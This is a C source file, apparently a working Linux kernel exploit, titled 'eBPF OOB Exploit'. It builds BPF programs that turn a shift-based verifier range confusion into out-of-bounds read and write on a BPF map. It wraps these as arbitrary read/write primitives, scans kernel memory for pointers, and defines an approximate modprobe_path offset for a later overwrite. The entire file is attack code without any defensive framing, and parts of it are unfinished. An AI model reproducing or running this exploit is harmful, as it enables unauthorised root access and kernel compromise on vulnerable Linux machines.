#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <errno.h>
#include <sys/syscall.h>
#include <linux/bpf.h>

#define I(c,d,s,o,i) ((struct bpf_insn){c,d,s,o,i})
#define LDV(D,F,O) I(0x18,D,4,0,F),I(0,0,0,0,O)
#define MI(D,V) I(0xb7,D,0,0,V)
#define MR(D,S) I(0xbf,D,S,0,0)
#define AI(O,D,V) I(0x07|(O),D,0,0,V)
#define AR(O,D,S) I(0x0f|(O),D,S,0,0)
#define LX(D,S,O) I(0x79,D,S,O,0)
#define SX(D,S,O) I(0x7b,D,S,O,0)
#define EX() I(0x95,0,0,0,0)

int mfd;
char log_buf[4096];

int bpf_(int c,union bpf_attr*a,int s){return syscall(__NR_bpf,c,a,s);}

int map_c(){
    union bpf_attr a={.map_type=2,.key_size=4,.value_size=256,.max_entries=1};
    return bpf_(0,&a,sizeof(a));
}

int map_u(void*k,void*v){
    union bpf_attr a={.map_fd=mfd,.key=(uint64_t)k,.value=(uint64_t)v};
    return bpf_(2,&a,sizeof(a));
}

int map_l(void*k,void*v){
    union bpf_attr a={.map_fd=mfd,.key=(uint64_t)k,.value=(uint64_t)v};
    return bpf_(1,&a,sizeof(a));
}

int prog_l(struct bpf_insn*p,int n){
    union bpf_attr a={
        .prog_type=1,.insns=(uint64_t)p,.insn_cnt=n,
        .license=(uint64_t)"GPL",.log_level=2,.log_size=sizeof(log_buf),
        .log_buf=(uint64_t)log_buf
    };
    int r=bpf_(5,&a,sizeof(a));
    if(r<0)printf("ERR:%d\n%s\n",errno,log_buf);
    return r;
}

int prog_r(int f){
    char d[64]={0};
    union bpf_attr a={.test.prog_fd=f,.test.data_in=(uint64_t)d,.test.data_size_in=64,.test.repeat=1};
    return bpf_(10,&a,sizeof(a));
}

/*
 * OOB read using ARSH confusion:
 * 1) r7 = map[0] & 0x3F (bounded [0,63])
 * 2) r8 = 1 << r7 (result in [1, 2^63])
 * 3) r8 = r8 ARSH 63 (0 if positive, -1 if negative)
 * 4) r8 = r8 & offset (0 or offset)
 * 5) read from map_ptr + r8
 */
int oob_read(int64_t off){
    struct bpf_insn p[]={
        LDV(6,mfd,0),
        LX(7,6,0),
        AI(0x50,7,0x3F),    // r7 &= 0x3F
        MI(8,1),
        AR(0x60,8,7),       // r8 <<= r7
        MI(9,63),
        AR(0xc0,8,9),       // r8 = (int64_t)r8 >> 63 (ARSH)
        MI(1,off&0xFFFFFFFF),
        MI(2,(off>>32)&0xFFFFFFFF),
        AI(0x60,2,32),      // r2 <<= 32
        AR(0x40,1,2),       // r1 |= r2
        AR(0x50,8,1),       // r8 &= r1 (offset)
        AR(0x00,6,8),       // r6 += r8
        LX(0,6,0),
        LDV(1,mfd,0),
        SX(1,0,8),
        SX(1,8,16),
        MI(0,0),
        EX(),
    };
    return prog_l(p,sizeof(p)/sizeof(p[0]));
}

int oob_write(int64_t off,uint64_t val){
    struct bpf_insn p[]={
        LDV(6,mfd,0),
        LX(7,6,0),
        AI(0x50,7,0x3F),
        MI(8,1),
        AR(0x60,8,7),
        MI(9,63),
        AR(0xc0,8,9),
        MI(1,off&0xFFFFFFFF),
        MI(2,(off>>32)&0xFFFFFFFF),
        AI(0x60,2,32),
        AR(0x40,1,2),
        AR(0x50,8,1),
        AR(0x00,6,8),
        MI(3,val&0xFFFFFFFF),
        MI(4,(val>>32)&0xFFFFFFFF),
        AI(0x60,4,32),
        AR(0x40,3,4),
        SX(6,3,0),
        MI(0,0),
        EX(),
    };
    return prog_l(p,sizeof(p)/sizeof(p[0]));
}

uint64_t arb_read(int64_t off){
    uint32_t k=0;uint64_t v[32]={0};
    v[0]=63;
    map_u(&k,v);
    int fd=oob_read(off);
    if(fd<0)return 0;
    prog_r(fd);
    map_l(&k,v);
    close(fd);
    return v[1];
}

void arb_write(int64_t off,uint64_t val){
    uint32_t k=0;uint64_t v[32]={0};
    v[0]=63;
    map_u(&k,v);
    int fd=oob_write(off,val);
    if(fd<0)return;
    prog_r(fd);
    close(fd);
}

uint64_t kbase=0;
#define MODPROBE_OFF 0x1a4b200  // Approximate, need to find

int main(){
    printf("=== eBPF OOB Exploit ===\n");
    mfd=map_c();
    if(mfd<0){perror("map");return 1;}
    printf("map: %d\n",mfd);

    printf("Test read at 0...\n");
    uint64_t v=arb_read(0);
    printf("Got: 0x%lx\n",v);

    printf("Test read at 0x100...\n");
    v=arb_read(0x100);
    printf("Got: 0x%lx\n",v);

    // Scan for kernel ptrs
    printf("Scanning...\n");
    for(int64_t o=0;o<0x2000;o+=8){
        v=arb_read(o);
        if((v&0xFFFF000000000000ULL)==0xFFFF000000000000ULL){
            printf("+0x%lx: 0x%lx\n",o,v);
        }
    }

    close(mfd);
    return 0;
}
